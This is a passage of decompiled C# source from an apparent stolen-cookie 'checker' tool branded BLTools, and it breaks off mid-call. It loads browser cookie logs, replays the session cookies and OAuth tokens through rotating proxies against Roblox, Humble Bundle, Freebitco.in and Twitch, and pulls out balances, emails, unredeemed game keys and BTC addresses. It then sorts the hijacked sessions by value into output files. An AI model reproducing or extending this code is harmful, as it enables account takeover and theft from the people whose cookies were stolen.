										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Robux.txt", string.Concat(new string[]
									{
										link,
										"\r\nUsername: ",
										text5,
										"\r\nProfile: ",
										id,
										"\r\nPremium: ",
										premium,
										"\r\nRobux: ",
										robux,
										"\r\nRAP: ",
										rap.ToString(),
										"\r\nBalance: $",
										balance,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Robux"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Robux");
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Robux\\[",
										robux,
										" robux] [",
										rap.ToString(),
										" rap] [$",
										balance,
										"] [",
										text6,
										"].txt"
									}), text);
								}
								if (premium.Contains("Premium"))
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Roblox_Premium.txt", string.Concat(new string[]
									{
										link,
										"\r\nUsername: ",
										text5,
										"\r\nProfile: ",
										id,
										"\r\nPremium: ",
										premium,
										"\r\nRobux: ",
										robux,
										"\r\nRAP: ",
										rap.ToString(),
										"\r\nBalance: $",
										balance,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (rap > 0)
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Rap.txt", string.Concat(new string[]
									{
										link,
										"\r\nUsername: ",
										text5,
										"\r\nProfile: ",
										id,
										"\r\nPremium: ",
										premium,
										"\r\nRobux: ",
										robux,
										"\r\nRAP: ",
										rap.ToString(),
										"\r\nBalance: $",
										balance,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Rap"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Rap");
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Rap\\[",
										rap.ToString(),
										" rap] [",
										robux,
										" robux] [$",
										balance,
										"] [",
										text6,
										"].txt"
									}), text);
								}
								if (!(balance == "0"))
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nUsername: ",
										text5,
										"\r\nProfile: ",
										id,
										"\r\nPremium: ",
										premium,
										"\r\nRobux: ",
										robux,
										"\r\nRAP: ",
										rap.ToString(),
										"\r\nBalance: $",
										balance,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance");
									}
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\[$",
										balance,
										"] [",
										rap.ToString(),
										" rap] [",
										robux,
										" robux] [",
										text6,
										"].txt"
									}), text);
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.robloxCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001A RID: 26 RVA: 0x00007920 File Offset: 0x00005B20
		private string HumblebundleChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("humblebundle.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.humble_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("_simpleauth_sess") && !httpRequest.Cookies.ContainsKey("cjUser") && !httpRequest.Cookies.ContainsKey("cjConsent") && !httpRequest.Cookies.ContainsKey("__ssid"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						httpRequest.AddHeader(HttpHeader.Accept, "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://www.humblebundle.com/user/wallet?hmb_source=navbar", null).ToString();
						if (text3.Contains("<div class=\"balance\">") || text3.Contains("\"email\": \""))
						{
							string text4 = this.resfold + "\\HumbleBundle";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							httpRequest.AddHeader(HttpHeader.Accept, "application/json");
							string str = MainWindow.Pars(text3, "<div class=\"balance\">", "<hr>", 0);
							string text5 = string.Empty;
							if (text3.Contains("\"email\": \""))
							{
								text5 = MainWindow.Pars(text3, "\"email\": \"", "\"", 0);
							}
							else
							{
								text5 = "Not Found";
							}
							string[] array4 = str.Substrings("<div>", "</div>", StringComparison.Ordinal);
							if (array4.Length == 3)
							{
								if (array4[0].Length > 0)
								{
									str = array4[0];
								}
								if (array4[1].Length > 0)
								{
									str = array4[0] + array4[1];
								}
								if (array4[2].Length > 0)
								{
									str = array4[0] + array4[1] + array4[2];
								}
							}
							else
							{
								if (array4[0].Length > 0)
								{
									str = array4[0];
								}
								if (array4[1].Length > 0)
								{
									str = array4[0] + array4[1];
								}
							}
							array4 = str.Substrings("<span>", "</span>", StringComparison.Ordinal);
							string wfunds = string.Empty;
							string exwfunds = string.Empty;
							string dateexp = string.Empty;
							if (array4.Length >= 5)
							{
								wfunds = string.Join("", new string[]
								{
									array4[0] + " " + array4[1]
								});
								exwfunds = string.Join("", new string[]
								{
									array4[2] + " " + array4[3]
								});
								dateexp = string.Join("", new string[]
								{
									array4[4] + " " + array4[5]
								});
							}
							else
							{
								wfunds = string.Join("", new string[]
								{
									array4[0] + " " + array4[1]
								});
								exwfunds = string.Join("", new string[]
								{
									array4[2] + " " + array4[3]
								});
								dateexp = "Wallet Credit Expiration: Not Found";
							}
							text3 = httpRequest.Get("https://www.humblebundle.com/api/v1/user/order", null).ToString();
							string[] array5 = text3.Substrings("\"gamekey\":\"", "\"", StringComparison.Ordinal);
							string text6 = string.Empty;
							if (array5.Length != 0)
							{
								string text7 = string.Empty;
								for (int i = 0; i < array5.Length; i++)
								{
									text7 = text7 + "&gamekeys=" + array5[i];
								}
								text3 = httpRequest.Get("https://www.humblebundle.com/api/v1/orders?all_tpkds=true" + text7, null).ToString();
								string[] array6 = text3.Substrings("\"all_tpks\":[", "\"total\":", StringComparison.Ordinal);
								if (array6.Length != 0)
								{
									for (int j = 0; j < array6.Length; j++)
									{
										string text8 = MainWindow.Pars(array6[j], "\"human_name\":\"", "\"", 0);
										if (text8 != "")
										{
											string text9 = MainWindow.Pars(array6[j], "\"key_type_human_name\":\"", "\"", 0);
											string text10 = MainWindow.Pars(array6[j], "\"redeemed_key_val\":\"", "\"", 0);
											string text11 = MainWindow.Pars(array6[j], "\"claimed\":", ",", 0);
											text6 = string.Concat(new string[]
											{
												text6,
												text9,
												" | ",
												text8,
												" | ",
												text10,
												" | Activated: ",
												text11,
												"\r\n"
											});
										}
									}
								}
								else
								{
									text6 = "Keys Not Found\r\n";
								}
							}
							else
							{
								text6 = "Keys Not Found\r\n";
							}
							if (this.soft)
							{
								if (!text6.Contains("Keys Not Found") || (!wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" $0.00 USD") && !exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" $0.00 USD") && !wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" €0.00 EUR") && !exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" €0.00 EUR") && !wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" 0,00\u00a0€ EUR") && !exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" 0,00\u00a0€ EUR")))
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[HumbleBundle] : ",
											wfunds,
											" | ",
											exwfunds,
											" | ",
											dateexp,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.humble_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											wfunds.Split(new char[]
											{
												':'
											})[1].Trim(),
											"] ",
											folder
										}));
										string text12 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											wfunds.Split(new char[]
											{
												':'
											})[1].Trim(),
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text12))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text12);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text12,
											"\\",
											wfunds.Split(new char[]
											{
												':'
											})[1].Trim(),
											" [",
											text5,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											text5,
											"\r\n",
											wfunds,
											"\r\n",
											exwfunds,
											"\r\n",
											dateexp,
											"\r\n-----Keys-----\r\n",
											text6,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text12 + "\\cookies_" + text5 + ".txt", text);
									}
								}
								string text13 = this.resfold + "\\HumbleBundle Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text13))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text13);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text13,
									"\\",
									wfunds.Split(new char[]
									{
										':'
									})[1].Trim(),
									" [",
									text5,
									"].txt"
								}), text);
								if (wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" $0.00 USD") || exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" $0.00 USD") || wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" €0.00 EUR") || exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" €0.00 EUR") || wfunds.Split(new char[]
								{
									':'
								})[1].Contains(" 0,00\u00a0€ EUR") || exwfunds.Split(new char[]
								{
									':'
								})[1].Contains(" 0,00\u00a0€ EUR"))
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										text5,
										"\r\n",
										wfunds,
										"\r\n",
										exwfunds,
										"\r\n",
										dateexp,
										"\r\n-----Keys-----\r\n",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										text5,
										"\r\n",
										wfunds,
										"\r\n",
										exwfunds,
										"\r\n",
										dateexp,
										"\r\n-----Keys-----\r\n",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (!text6.Contains("Keys Not Found"))
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Keys.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										text5,
										"\r\n",
										wfunds,
										"\r\n",
										exwfunds,
										"\r\n",
										dateexp,
										"\r\n-----Keys-----\r\n",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (text6.Contains("Activated: false"))
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Not_Activated_Keys.txt", string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											text5,
											"\r\n",
											wfunds,
											"\r\n",
											exwfunds,
											"\r\n",
											dateexp,
											"\r\n-----Keys-----\r\n",
											text6,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.humbleCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (Exception ex)
				{
					if (ex.ToString().Contains("Status code: 401") || ex.ToString().Contains("Status code: 413") || ex.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001B RID: 27 RVA: 0x00008AF0 File Offset: 0x00006CF0
		private string FreeBTCChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.AllowAutoRedirect = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "application/json, text/plain, */*");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 YaBrowser/21.11.3.940 Yowser/2.5 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("freebitco.in") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.freebtc_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("password") || !httpRequest.Cookies.ContainsKey("btc_address"))
						{
							result = "false";
							break;
						}
						string text3 = httpRequest.Get("https://freebitco.in/", null).ToString();
						if (text3.Contains("logout_link"))
						{
							string text4 = this.resfold + "\\Freebitco.in";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string balance = MainWindow.Pars(text3, "<span id=\"balance\">", "<", 0) + " BTC";
							string btc = MainWindow.Pars(httpRequest.Cookies.ToString(), "btc_address=", ";", 0);
							if (this.soft)
							{
								if (balance == "0.00000000 BTC")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" | Address: ",
										btc,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Freebitco.in] : ",
											balance,
											" | Address: ",
											btc,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.freebtc_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											"] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\" + balance + ".txt", string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											balance,
											" | Address: ",
											btc,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\cookies_" + balance + ".txt", text);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" | Address: ",
										btc,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text6 = this.resfold + "\\Freebitco.in Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text6,
									"\\[",
									balance,
									"] [",
									btc,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.freebtcCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001C RID: 28 RVA: 0x00009534 File Offset: 0x00007734
		private string TwitchChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.AllowAutoRedirect = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "application/vnd.twitchtv.v3+json");
							httpRequest.UserAgent = "curl/7.43.0";
						}
						string text = string.Empty;
						string text2 = string.Empty;
						if (this.soft)
						{
							foreach (string text3 in source.Distinct<string>())
							{
								try
								{
									if (text3.Contains("\t") && text3.Contains(".") && text3.Contains("/") && text3.Split(new char[]
									{
										'\t'
									})[0].Contains("twitch.tv") && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text3.Split(new char[]
										{
											'\t'
										})[5], text3.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.twitch_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text3.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text3.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text3.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[5] == "auth-token")
										{
											text2 = text3.Split(new char[]
											{
												'\t'
											})[6];
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!(text2 != ""))
						{
							result = "false";
							break;
						}
						httpRequest.Authorization = "OAuth " + text2;
						string text4 = httpRequest.Get("https://id.twitch.tv/oauth2/validate", null).ToString();
						if (text4.Contains("\"user_id\":\""))
						{
							string text5 = this.resfold + "\\Twitch";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							string text6 = MainWindow.Pars(text4, "\"client_id\":\"", "\"", 0);
							string login = MainWindow.Pars(text4, "\"login\":\"", "\"", 0);
							string text7 = MainWindow.Pars(text4, "\"user_id\":\"", "\"", 0);
							httpRequest.Authorization = "OAuth " + text2;
							httpRequest.AddHeader("Client-Id", text6);
							httpRequest.AddHeader("Client-Version", "5dc7fc57-a829-46b9-be66-63f37be965f0");
							httpRequest.AddHeader("Accept", "*/*");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36";
							text4 = httpRequest.Post("https://gql.twitch.tv/gql#origin=twilight", string.Concat(new string[]
							{
